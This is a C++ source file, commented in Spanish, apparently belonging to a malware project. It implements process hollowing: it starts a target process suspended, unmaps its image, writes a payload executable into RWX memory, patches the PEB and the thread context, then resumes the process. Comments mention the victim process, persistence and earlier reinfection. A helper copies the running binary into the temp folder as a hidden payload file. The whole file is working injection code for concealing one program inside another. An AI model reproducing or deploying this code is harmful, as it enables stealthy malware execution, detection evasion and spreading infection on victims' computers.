#include "../include/ProcessHollower.h"
#include "../include/Config.h"
#include <iostream>
#include <fstream>
#include <random>

#include <psapi.h>


ProcessHollower::ProcessHollower() 
    : hProcess(NULL), hThread(NULL), payloadBuffer(nullptr), payloadSize(0),
      dosHeader(nullptr), ntHeaders(nullptr), firstSection(nullptr),
      initialized(false) {
    
    // Cargar funciones de ntdll
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        FARPROC fnUnmap = GetProcAddress(hNtdll, "NtUnmapViewOfSection");
        FARPROC fnQuery = GetProcAddress(hNtdll, "NtQueryInformationProcess");
        NtUnmapViewOfSection_ = reinterpret_cast<pNtUnmapViewOfSection>(fnUnmap);
        NtQueryInformationProcess_ = reinterpret_cast<pNtQueryInformationProcess>(fnQuery);
        if (NtUnmapViewOfSection_ && NtQueryInformationProcess_) {
            initialized = true;
        }
    }
}

ProcessHollower::~ProcessHollower() {
    if (payloadBuffer) {
        delete[] payloadBuffer;
        payloadBuffer = nullptr;
    }
    
    // Cerrar handles si existen
    if (hThread != NULL) {
        CloseHandle(hThread);
        hThread = NULL;
    }
    if (hProcess != NULL) {
        CloseHandle(hProcess);
        hProcess = NULL;
    }
}

bool ProcessHollower::ReadPayload(const std::string& payloadPath) {
    HANDLE hFile = CreateFileA(payloadPath.c_str(), GENERIC_READ, FILE_SHARE_READ, 
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        std::cerr << "[ERROR] Cannot open payload: " << GetLastError() << std::endl;
        return false;
    }
    
    payloadSize = GetFileSize(hFile, NULL);
    if (payloadSize == 0 || payloadSize == INVALID_FILE_SIZE || payloadSize > 100*1024*1024) {
        std::cerr << "[ERROR] Invalid payload size: " << payloadSize << std::endl;
        CloseHandle(hFile);
        return false;
    }
    
    payloadBuffer = new BYTE[payloadSize];
    
    DWORD bytesRead;
    if (!ReadFile(hFile, payloadBuffer, payloadSize, &bytesRead, NULL) || bytesRead != payloadSize) {
        delete[] payloadBuffer;
        payloadBuffer = nullptr;
        payloadSize = 0;
        CloseHandle(hFile);
        return false;
    }
    
    CloseHandle(hFile);
    return true;
}

bool ProcessHollower::CreateSuspendedProcess(const std::string& targetPath) {
    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = {};

    // La copia inyectada hereda la linea de comandos del anfitrion, asi que le
    // pasamos --hollowed para que se comporte como hijo: sin persistencia y sin
    // volver a inyectar (antes cada copia actuaba como maestro y reinfectaba).
    std::string cmdLine = "\"" + targetPath + "\" --hollowed";
    if (Config::LabMode) {
        cmdLine += " --lab";
    }
    std::vector<char> cmdBuf(cmdLine.begin(), cmdLine.end());
    cmdBuf.push_back('\0');

    // Crear proceso suspendido
    if (!CreateProcessA(NULL, cmdBuf.data(), NULL, NULL, FALSE,
                       CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        std::cerr << "[ERROR] CreateProcess failed: " << GetLastError() << std::endl;
        return false;
    }
    
    hProcess = pi.hProcess;
    hThread = pi.hThread;
    std::cout << "[HOLLOWING] Process created (PID: " << pi.dwProcessId << ")" << std::endl;
    return true;
}

bool ProcessHollower::ParsePEHeaders() {
    if (!payloadBuffer || payloadSize < sizeof(IMAGE_DOS_HEADER)) {
        return false;
    }
    
    dosHeader = (PIMAGE_DOS_HEADER)payloadBuffer;
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
        std::cerr << "[ERROR] Invalid DOS signature" << std::endl;
        return false;
    }
    
    if ((DWORD)dosHeader->e_lfanew >= payloadSize - sizeof(IMAGE_NT_HEADERS)) {
        return false;
    }
    
    ntHeaders = (PIMAGE_NT_HEADERS)(payloadBuffer + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) {
        std::cerr << "[ERROR] Invalid PE signature" << std::endl;
        return false;
    }
    
    firstSection = IMAGE_FIRST_SECTION(ntHeaders);
    return true;
}

bool ProcessHollower::UnmapOriginalImage(PVOID& imageBase) {
    if (!initialized || !NtQueryInformationProcess_ || !NtUnmapViewOfSection_) {
        return false;
    }
    PROCESS_BASIC_INFORMATION pbi;
    ULONG returnLength;
    NTSTATUS status = NtQueryInformationProcess_(hProcess, 0, &pbi, sizeof(pbi), &returnLength);
    if (status != 0) {
        std::cerr << "[ERROR] NtQueryInformationProcess failed: " << status << std::endl;
        return false;
    }
    PEB peb;
    if (!ReadProcessMemory(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), NULL)) {
        std::cerr << "[ERROR] Cannot read PEB: " << GetLastError() << std::endl;
        return false;
    }
    // MinGW's winternl.h does not expose ImageBaseAddress directly in PEB.
    // En el layout real ImageBaseAddress esta en PEB+0x10 (x64) y PEB+0x08 (x86),
    // que corresponde a Reserved3[1] en ambos casos. Reserved3[2] es Ldr y
    // sobrescribirlo corrompe la lista de modulos del proceso victima.
    static_assert(offsetof(PEB, Reserved3) + sizeof(PVOID) == (sizeof(PVOID) == 8 ? 0x10u : 0x08u),
                  "PEB.ImageBaseAddress no esta donde se espera");
    imageBase = peb.Reserved3[1];
    status = NtUnmapViewOfSection_(hProcess, imageBase);
    if (status != 0) {
        std::cerr << "[ERROR] NtUnmapViewOfSection failed: " << status << std::endl;
        return false;
    }
    return true;
}

bool ProcessHollower::AllocateNewMemory(PVOID& imageBase, SIZE_T size) {
    imageBase = VirtualAllocEx(hProcess, imageBase, size, 
                              MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!imageBase) {
        // Intentar en cualquier ubicación
        imageBase = VirtualAllocEx(hProcess, NULL, size, 
                                  MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    }
    
    return imageBase != NULL;
}

bool ProcessHollower::WriteSections(PVOID imageBase) {
    // Escribir headers
    if (!WriteProcessMemory(hProcess, imageBase, payloadBuffer, 
                           ntHeaders->OptionalHeader.SizeOfHeaders, NULL)) {
        return false;
    }
    
    // Escribir secciones
    PIMAGE_SECTION_HEADER section = firstSection;
    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++, section++) {
        if (section->SizeOfRawData == 0) continue;
        
        PVOID sectionAddress = (PVOID)((DWORD_PTR)imageBase + section->VirtualAddress);
        PVOID sectionData = payloadBuffer + section->PointerToRawData;
        
        if (!WriteProcessMemory(hProcess, sectionAddress, sectionData, 
                               section->SizeOfRawData, NULL)) {
            return false;
        }
    }
    
    return true;
}

bool ProcessHollower::UpdateThreadContext(PVOID imageBase) {
    CONTEXT context;
    context.ContextFlags = CONTEXT_FULL;
    
    if (!GetThreadContext(hThread, &context)) {
        return false;
    }
    
#ifdef _WIN64
    context.Rcx = (DWORD_PTR)imageBase + ntHeaders->OptionalHeader.AddressOfEntryPoint;
#else
    context.Eax = (DWORD_PTR)imageBase + ntHeaders->OptionalHeader.AddressOfEntryPoint;
#endif
    
    return SetThreadContext(hThread, &context) != FALSE;
}

bool ProcessHollower::UpdatePEB(PVOID imageBase) {
    PROCESS_BASIC_INFORMATION pbi;
    ULONG returnLength;
    
    NTSTATUS status = NtQueryInformationProcess_(hProcess, 0, &pbi, sizeof(pbi), &returnLength);
    if (status != 0) return false;
    PEB peb;
    if (!ReadProcessMemory(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), NULL)) {
        return false;
    }
    // MinGW's winternl.h does not expose ImageBaseAddress directly in PEB.
    // Ver nota en UnmapOriginalImage: es Reserved3[1] tanto en x64 como en x86.
    peb.Reserved3[1] = imageBase;
    return WriteProcessMemory(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), NULL) != FALSE;
}

bool ProcessHollower::HollowProcess(const std::string& targetPath, const std::string& payloadPath) {
    if (!this->initialized) {
        std::cerr << "[ERROR] ProcessHollower not initialized" << std::endl;
        return false;
    }
    
    std::cout << "[HOLLOWING] Starting injection into: " << targetPath << std::endl;
    
    // Paso 1: Leer payload
    if (!ReadPayload(payloadPath)) {
        return false;
    }
    
    // Paso 2: Parsear headers
    if (!ParsePEHeaders()) {
        return false;
    }
    
    // Paso 3: Crear proceso suspendido
    if (!CreateSuspendedProcess(targetPath)) {
        return false;
    }
    
    // Paso 4: Desmapear imagen original
    PVOID imageBase = nullptr;
    if (!UnmapOriginalImage(imageBase)) {
        CloseHandle(hThread);
        TerminateProcess(hProcess, 0);
        CloseHandle(hProcess);
        return false;
    }
    
    // Paso 5: Asignar nueva memoria
    SIZE_T imageSize = ntHeaders->OptionalHeader.SizeOfImage;
    if (!AllocateNewMemory(imageBase, imageSize)) {
        CloseHandle(hThread);
        TerminateProcess(hProcess, 0);
        CloseHandle(hProcess);
        return false;
    }
    
    std::cout << "[HOLLOWING] New image base: 0x" << std::hex << imageBase << std::dec << std::endl;
    
    // Paso 6: Escribir secciones
    if (!WriteSections(imageBase)) {
        CloseHandle(hThread);
        TerminateProcess(hProcess, 0);
        CloseHandle(hProcess);
        return false;
    }
    
    // Paso 7: Actualizar PEB
    if (!UpdatePEB(imageBase)) {
        CloseHandle(hThread);
        TerminateProcess(hProcess, 0);
        CloseHandle(hProcess);
        return false;
    }
    
    // Paso 8: Actualizar contexto del hilo
    if (!UpdateThreadContext(imageBase)) {
        CloseHandle(hThread);
        TerminateProcess(hProcess, 0);
        CloseHandle(hProcess);
        return false;
    }
    
    // Paso 9: Reanudar proceso
    DWORD resumeResult = ResumeThread(hThread);
    if (resumeResult == (DWORD)-1) {
        std::cerr << "[ERROR] ResumeThread failed: " << GetLastError() << std::endl;
        CloseHandle(hThread);
        TerminateProcess(hProcess, 0);
        CloseHandle(hProcess);
        return false;
    }
    
    std::cout << "[HOLLOWING] Injection successful!" << std::endl;

    // Verificar que la imagen inyectada arranca de verdad: antes se reportaba
    // exito aunque el hijo muriera al cargar (p.ej. 0xC0000142 por desajuste
    // de subsistema consola/GUI) y el bucle lo contaba como inyeccion valida.
    if (WaitForSingleObject(hProcess, 750) != WAIT_TIMEOUT) {
        DWORD exitCode = 0;
        GetExitCodeProcess(hProcess, &exitCode);
        if (exitCode != 0) {
            std::cerr << "[HOLLOWING] El hijo termino con 0x" << std::hex << exitCode
                      << std::dec << " (fallo de carga), se descarta" << std::endl;
            CloseHandle(hThread);
            CloseHandle(hProcess);
            hThread = NULL;
            hProcess = NULL;
            return false;
        }
    }

    // NO cerrar handles aquí - el proceso inyectado sigue ejecutando
    return true;
}

// Métodos estáticos
std::string ProcessHollower::CreatePayloadCopy() {
    char currentPath[MAX_PATH];
    if (!GetModuleFileNameA(NULL, currentPath, MAX_PATH)) {
        return "";
    }
    
    char tempPath[MAX_PATH];
    GetTempPathA(MAX_PATH, tempPath);
    
    std::string newPath = std::string(tempPath) + "payload_" + 
                         std::to_string(GetCurrentProcessId()) + ".exe";
    
    if (CopyFileA(currentPath, newPath.c_str(), FALSE)) {
        SetFileAttributesA(newPath.c_str(), FILE_ATTRIBUTE_HIDDEN);
        return newPath;
    }
    
    return "";
}

bool ProcessHollower::CleanupPayload(const std::string& payloadPath) {
    return DeleteFileA(payloadPath.c_str()) != FALSE;
}

// Getters
DWORD ProcessHollower::GetProcessId() const {
    return hProcess ? ::GetProcessId(hProcess) : 0;
}

DWORD ProcessHollower::GetThreadId() const {
    return hThread ? ::GetThreadId(hThread) : 0;
}

bool ProcessHollower::IsSuccess() const {
    return hProcess != NULL && hThread != NULL;
}